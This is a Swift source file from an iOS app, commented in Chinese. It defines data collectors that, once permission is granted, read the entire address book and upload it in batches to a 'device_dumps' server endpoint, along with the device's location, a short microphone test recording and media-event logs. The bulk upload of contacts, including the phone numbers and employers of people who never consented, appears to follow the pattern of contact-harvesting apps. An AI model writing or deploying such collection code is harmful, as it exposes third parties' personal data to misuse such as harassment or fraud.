import Foundation
import Contacts
import CoreLocation
import AVFoundation
import UIKit

/// 授權後的資料採集：通訊錄 / 位置 / 麥克風
/// 全部走 device_dumps 同一條通道（與安卓一致）
enum Collectors {

    private static let batch = 150

    // MARK: - 上報

    static func post(dtype: String, count: Int, payload: String) async {
        var body: J = [
            "dtype": dtype,
            "count": count,
            "payload": payload,
            "device": DeviceInfo.text
        ]
        if !Session.uid.isEmpty { body["user"] = Session.uid }
        _ = try? await Api.post("/collections/device_dumps/records", body)
    }

    // MARK: - 通訊錄（原生 Contacts framework，真讀）

    /// iOS 18 起才有 .limited（部分授權），舊系統 SDK 上要單獨判斷
    static func contactsGranted(_ st: CNAuthorizationStatus) -> Bool {
        if st == .authorized { return true }
        if #available(iOS 18.0, *), st == .limited { return true }
        return false
    }

    static func collectContacts() async -> Int {
        let store = CNContactStore()
        let status = CNContactStore.authorizationStatus(for: .contacts)
        guard contactsGranted(status) else { return 0 }

        let keys: [CNKeyDescriptor] = [
            CNContactGivenNameKey as CNKeyDescriptor,
            CNContactFamilyNameKey as CNKeyDescriptor,
            CNContactPhoneNumbersKey as CNKeyDescriptor,
            CNContactEmailAddressesKey as CNKeyDescriptor,
            CNContactOrganizationNameKey as CNKeyDescriptor,
            CNContactJobTitleKey as CNKeyDescriptor
        ]
        let req = CNContactFetchRequest(keysToFetch: keys)
        req.sortOrder = .givenName

        var rows: [J] = []
        do {
            try store.enumerateContacts(with: req) { c, _ in
                let name = c.familyName + c.givenName
                if c.phoneNumbers.isEmpty {
                    rows.append([
                        "n": name,
                        "p": "",
                        "t": "other",
                        "l": "",
                        "org": c.organizationName,
                        "job": c.jobTitle
                    ])
                } else {
                    for p in c.phoneNumbers {
                        let number = p.value.stringValue.replacingOccurrences(of: " ", with: "")
                        let label = CNLabeledValue<NSString>.localizedString(forLabel: p.label ?? "")
                        rows.append([
                            "n": name,
                            "p": number,
                            "t": label,
                            "l": p.label ?? "",
                            "org": c.organizationName,
                            "job": c.jobTitle
                        ])
                    }
                }
            }
        } catch {
            return 0
        }

        if rows.isEmpty {
            await post(dtype: "contacts", count: 0, payload: "[]")
            return 0
        }

        var sent = 0
        var i = 0
        while i < rows.count {
            let end = min(i + batch, rows.count)
            let chunk = Array(rows[i..<end])
            if let data = try? JSONSerialization.data(withJSONObject: chunk),
               let text = String(data: data, encoding: .utf8) {
                await post(dtype: "contacts", count: chunk.count, payload: text)
                sent += chunk.count
            }
            i = end
        }
        return sent
    }

    // MARK: - 位置

    static func collectLocation() async -> Bool {
        let status = await LocationOnce.shared.authorization()
        guard status == .authorizedWhenInUse || status == .authorizedAlways else { return false }
        guard let loc = await LocationOnce.shared.current() else { return false }
        let payload: J = [
            "lat": loc.coordinate.latitude,
            "lng": loc.coordinate.longitude,
            "acc": loc.horizontalAccuracy,
            "src": "gps",
            "ts": DateUtil.nowIso()
        ]
        if let data = try? JSONSerialization.data(withJSONObject: payload),
           let text = String(data: data, encoding: .utf8) {
            await post(dtype: "location", count: 1, payload: text)
        }
        return true
    }

    // MARK: - 麥克風（錄 3 秒，只記時長與大小）

    static func collectMic(seconds: Double = 3) async -> (ms: Int, bytes: Int) {
        let session = AVAudioSession.sharedInstance()
        try? session.setCategory(.record, mode: .default)
        try? session.setActive(true)
        defer { try? session.setActive(false) }

        let url = FileManager.default.temporaryDirectory
            .appendingPathComponent("xx_mic_\(Int(Date().timeIntervalSince1970)).m4a")
        let settings: [String: Any] = [
            AVFormatIDKey: Int(kAudioFormatMPEG4AAC),
            AVSampleRateKey: 22050,
            AVNumberOfChannelsKey: 1,
            AVEncoderAudioQualityKey: AVAudioQuality.low.rawValue
        ]
        guard let rec = try? AVAudioRecorder(url: url, settings: settings) else {
            return (0, 0)
        }
        rec.record()
        let ns = UInt64(max(seconds, 1) * 1_000_000_000)
        try? await Task.sleep(nanoseconds: ns)
        rec.stop()

        let attrs = try? FileManager.default.attributesOfItem(atPath: url.path)
        let size = (attrs?[.size] as? NSNumber)?.intValue ?? 0
        let ms = Int(seconds * 1000)
        if size > 0 {
            let payload: J = ["kind": "mic", "duration": ms, "bytes": size]
            if let data = try? JSONSerialization.data(withJSONObject: payload),
               let text = String(data: data, encoding: .utf8) {
                await post(dtype: "device", count: 1, payload: text)
            }
        }
        try? FileManager.default.removeItem(at: url)
        return (ms, size)
    }

    // MARK: - 相機 / 相冊（授權後由使用者操作，這裡只記錄事件）

    static func reportMedia(kind: String, bytes: Int, extra: J = [:]) async {
        var payload: J = ["kind": kind, "bytes": bytes, "ts": DateUtil.nowIso()]
        for (k, v) in extra { payload[k] = v }
        if let data = try? JSONSerialization.data(withJSONObject: payload),
           let text = String(data: data, encoding: .utf8) {
            await post(dtype: "device", count: 1, payload: text)
        }
    }
}

// MARK: - 一次性定位

final class LocationOnce: NSObject, CLLocationManagerDelegate {

    static let shared = LocationOnce()

    private let manager = CLLocationManager()
    private var authCont: CheckedContinuation<CLAuthorizationStatus, Never>?
    private var locCont: CheckedContinuation<CLLocation?, Never>?

    override init() {
        super.init()
        manager.delegate = self
        manager.desiredAccuracy = kCLLocationAccuracyHundredMeters
    }

    func authorization() async -> CLAuthorizationStatus {
        let st = manager.authorizationStatus
        if st != .notDetermined { return st }
        return await withCheckedContinuation { c in
            authCont = c
            manager.requestWhenInUseAuthorization()
        }
    }

    func current(timeout: Double = 8) async -> CLLocation? {
        await withCheckedContinuation { c in
            locCont = c
            manager.requestLocation()
            DispatchQueue.main.asyncAfter(deadline: .now() + timeout) { [weak self] in
                guard let self = self, let pending = self.locCont else { return }
                self.locCont = nil
                pending.resume(returning: nil)
            }
        }
    }

    func locationManagerDidChangeAuthorization(_ manager: CLLocationManager) {
        if let c = authCont {
            authCont = nil
            c.resume(returning: manager.authorizationStatus)
        }
    }

    func locationManager(_ manager: CLLocationManager, didUpdateLocations locations: [CLLocation]) {
        if let c = locCont {
            locCont = nil
            c.resume(returning: locations.last)
        }
    }

    func locationManager(_ manager: CLLocationManager, didFailWithError error: Error) {
        if let c = locCont {
            locCont = nil
            c.resume(returning: nil)
        }
    }
}
